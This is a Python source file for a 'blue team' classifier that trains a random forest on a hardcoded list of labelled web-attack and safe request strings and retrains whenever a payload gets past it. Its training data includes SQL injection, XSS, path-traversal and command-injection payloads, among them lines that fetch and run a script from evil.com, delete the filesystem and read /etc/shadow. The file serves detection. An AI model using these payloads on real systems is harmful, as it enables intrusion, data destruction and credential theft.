# blue_team.py
import os
import joblib
import pandas as pd
from sklearn.ensemble import RandomForestClassifier
from sklearn.model_selection import train_test_split
from sklearn.metrics import accuracy_score
from feature_extractor import extract_features, FEATURE_NAMES


# ── Hardcoded dataset — no CSV parsing issues ─────────────────────────────────
# (payload, label)  label: 1=attack, 0=safe
TRAINING_DATA = [
    # SQL Injection
    ("OR 1=1--",                                          1),
    ("admin--",                                           1),
    ("UNION SELECT null--",                               1),
    ("UNION SELECT username password FROM users--",       1),
    ("DROP TABLE users--",                                1),
    ("1 UNION SELECT 1 2 3--",                            1),
    ("AND SLEEP(5)--",                                    1),
    ("GROUP BY columnnames having 1=1--",                 1),
    ("SELECT * FROM users WHERE id=1",                    1),
    ("SELECT username FROM admin--",                      1),
    ("INSERT INTO users VALUES hacker pass",              1),
    ("DELETE FROM users WHERE 1=1",                       1),
    ("UPDATE users SET password=hacked",                  1),
    ("WAITFOR DELAY 0:0:5--",                             1),
    ("SELECT LOAD_FILE /etc/passwd--",                    1),
    ("HAVING 1=1--",                                      1),
    ("sElEcT * fRoM uSeRs",                               1),
    ("SeLeCt PaSsWoRd FrOm AdMiN",                       1),
    ("uNiOn SeLeCt NuLl--",                               1),
    ("AND 1=2 UNION SELECT 1 table_name--",               1),
    ("AND 1=(SELECT COUNT(*) FROM tabname);--",           1),
    ("OR x=x",                                            1),
    ("OR a=a",                                            1),
    ("UNION SELECT null null null--",                     1),
    ("SELECT * FROM information_schema.tables",           1),
    ("1; SELECT * FROM information_schema.tables--",      1),
    # XSS
    ("<script>alert(XSS)</script>",                       1),
    ("<script>document.cookie</script>",                  1),
    ("<img src=x onerror=alert(1)>",                      1),
    ("<svg onload=alert(1)>",                             1),
    ("javascript:alert(document.cookie)",                 1),
    ("<body onload=alert(XSS)>",                          1),
    ("<script>alert(1)</script>",                         1),
    ("<iframe src=javascript:alert(1)>",                  1),
    ("<input type=text onfocus=alert(1) autofocus>",      1),
    ("<ScRiPt>alert(1)</ScRiPt>",                         1),
    ("<SCRIPT>alert(XSS)</SCRIPT>",                       1),
    ("<IMG SRC=JaVaScRiPt:alert(XSS)>",                   1),
    ("<script src=http://evil.com/x.js>",                 1),
    ("<div onmouseover=alert(1)>hover me</div>",          1),
    # Path Traversal
    ("../../../../etc/passwd",                            1),
    ("../../../../etc/shadow",                            1),
    ("../../../windows/system32/config/sam",              1),
    ("....//....//....//etc/passwd",                      1),
    ("/etc/passwd",                                       1),
    ("/etc/shadow",                                       1),
    ("/proc/self/environ",                                1),
    ("c:\\windows\\system32\\cmd.exe",                    1),
    ("..%2F..%2F..%2Fetc%2Fpasswd",                       1),
    ("%2e%2e%2f%2e%2e%2fetc%2fpasswd",                    1),
    # Command Injection
    ("; ls -la",                                          1),
    ("| cat /etc/passwd",                                 1),
    ("&& whoami",                                         1),
    ("; rm -rf /",                                        1),
    ("$(cat /etc/passwd)",                                1),
    ("; uname -a",                                        1),
    ("| dir c:\\",                                        1),
    ("&& net localgroup administrators hacker /add",      1),
    ("; curl http://evil.com/shell.sh | bash",            1),
    ("| wget http://evil.com/malware -O /tmp/m && chmod +x /tmp/m", 1),
    # Encoded attacks
    ("%27%20OR%20%271%27%3D%271",                         1),
    ("%3Cscript%3Ealert%281%29%3C%2Fscript%3E",           1),
    ("%22%3E%3Cscript%3Ealert%281%29%3C%2Fscript%3E",    1),
    ("%2527",                                             1),
    ("%00",                                               1),
    ("%0a cat /etc/passwd",                               1),
    # Safe traffic
    ("hello world",                                       0),
    ("user@example.com",                                  0),
    ("productID=123",                                     0),
    ("search=laptop bags",                                0),
    ("username=john_doe",                                 0),
    ("page=2",                                            0),
    ("category=electronics",                              0),
    ("price=499",                                         0),
    ("sort=asc",                                          0),
    ("filter=new",                                        0),
    ("name=Alice Smith",                                  0),
    ("email=alice@gmail.com",                             0),
    ("city=New York",                                     0),
    ("country=India",                                     0),
    ("zip=110001",                                        0),
    ("phone=9876543210",                                  0),
    ("message=Hello how are you",                         0),
    ("comment=Great product love it",                     0),
    ("feedback=The service was excellent",                0),
    ("order_id=ORD123456",                                0),
    ("product=iPhone 15",                                 0),
    ("quantity=2",                                        0),
    ("color=blue",                                        0),
    ("size=medium",                                       0),
    ("brand=Nike",                                        0),
    ("date=2024-01-15",                                   0),
    ("language=en",                                       0),
    ("timezone=UTC",                                      0),
    ("currency=USD",                                      0),
    ("format=json",                                       0),
    ("limit=10",                                          0),
    ("offset=0",                                          0),
    ("id=42",                                             0),
    ("user_id=1001",                                      0),
    ("token=abc123def456",                                0),
    ("session=xyz789",                                    0),
    ("version=2.0",                                       0),
    ("callback=handleResponse",                           0),
    ("redirect=/dashboard",                               0),
    ("q=best python tutorials",                           0),
    ("tag=machine learning",                              0),
    ("author=john",                                       0),
]


class BlueTeamDefender:

    def __init__(self):
        self.model_path  = "models/blue_team.pkl"
        self.model       = None
        self.version     = 1
        self.accuracy    = 0.0
        self.total_seen  = 0
        self.total_blocked  = 0
        self.total_bypassed = 0
        self.accuracy_history = []
        # Extra bypass examples collected at runtime
        self.bypass_examples = []

        self.bypass_examples_path = "dataset/bypass_examples.csv"

        if os.path.exists(self.model_path):
            print("Loading existing model from disk...")
            self.load_model()
            self.load_bypass_examples()
        else:
            print("No model found. Training from dataset...")
            self.train_from_dataset()

    def train_from_dataset(self):
        """Train Random Forest on TRAINING_DATA + any runtime bypass examples."""

        # Combine base data with runtime bypass examples
        all_data = TRAINING_DATA + self.bypass_examples

        payloads = [row[0] for row in all_data]
        labels   = [row[1] for row in all_data]

        print(f"Training on {len(all_data)} examples "
              f"({len(TRAINING_DATA)} base + {len(self.bypass_examples)} bypass)")

        # Convert each payload string → feature vector
        X = [extract_features(p) for p in payloads]
        y = labels

        X_train, X_test, y_train, y_test = train_test_split(
            X, y, test_size=0.2, random_state=42
        )

        self.model = RandomForestClassifier(
            n_estimators=100,
            max_depth=10,
            random_state=42,
            class_weight='balanced'
        )
        self.model.fit(X_train, y_train)

        preds = self.model.predict(X_test)
        self.accuracy = round(accuracy_score(y_test, preds) * 100, 2)
        self.accuracy_history.append(self.accuracy)

        print(f"Model v{self.version} trained. Accuracy: {self.accuracy}%")
        self.save_model()

    def defend(self, payload):
        """Classify one payload — returns verdict, confidence, features."""
        features   = extract_features(payload)
        prediction = self.model.predict([features])[0]
        proba      = self.model.predict_proba([features])[0]
        confidence = round(max(proba) * 100, 1)

        self.total_seen += 1
        is_attack = bool(prediction == 1)

        if is_attack:
            self.total_blocked += 1
            verdict = "BLOCKED"
        else:
            self.total_bypassed += 1
            verdict = "BYPASS"

        return {
            "payload":       payload,
            "verdict":       verdict,
            "is_attack":     is_attack,
            "confidence":    confidence,
            "features":      dict(zip(FEATURE_NAMES, features)),
            "model_version": self.version,
        }

    def retrain(self, bypass_payload):
        """Add bypass to runtime memory and retrain immediately."""
        self.bypass_examples.append((bypass_payload, 1))
        self.version += 1
        print(f"Bypass logged. Retraining → v{self.version}...")
        self.train_from_dataset()
        return {
            "new_accuracy":  self.accuracy,
            "model_version": self.version,
        }

    def save_model(self):
        os.makedirs("models", exist_ok=True)
        joblib.dump(self.model, self.model_path)
        self.save_bypass_examples()

    def load_model(self):
        self.model = joblib.load(self.model_path)
        print("Model loaded from disk.")

    def save_bypass_examples(self):
        """Save runtime bypass examples to CSV."""
        if not self.bypass_examples:
            return
        os.makedirs("dataset", exist_ok=True)
        df = pd.DataFrame(self.bypass_examples, columns=['payload', 'label'])
        df.to_csv(self.bypass_examples_path, index=False)
        print(f"Saved {len(self.bypass_examples)} bypass examples to disk.")

    def load_bypass_examples(self):
        """Load runtime bypass examples from CSV."""
        if os.path.exists(self.bypass_examples_path):
            df = pd.read_csv(self.bypass_examples_path)
            self.bypass_examples = list(df.itertuples(index=False, name=None))
            print(f"Loaded {len(self.bypass_examples)} bypass examples from disk.")
            # Update version based on number of bypasses
            self.version += len(self.bypass_examples)

    def get_stats(self):
        bypass_rate = round(
            self.total_bypassed / max(self.total_seen, 1) * 100, 1
        )
        return {
            "accuracy":         self.accuracy,
            "model_version":    self.version,
            "total_seen":       self.total_seen,
            "total_blocked":    self.total_blocked,
            "total_bypassed":   self.total_bypassed,
            "bypass_rate":      bypass_rate,
            "accuracy_history": self.accuracy_history,
        }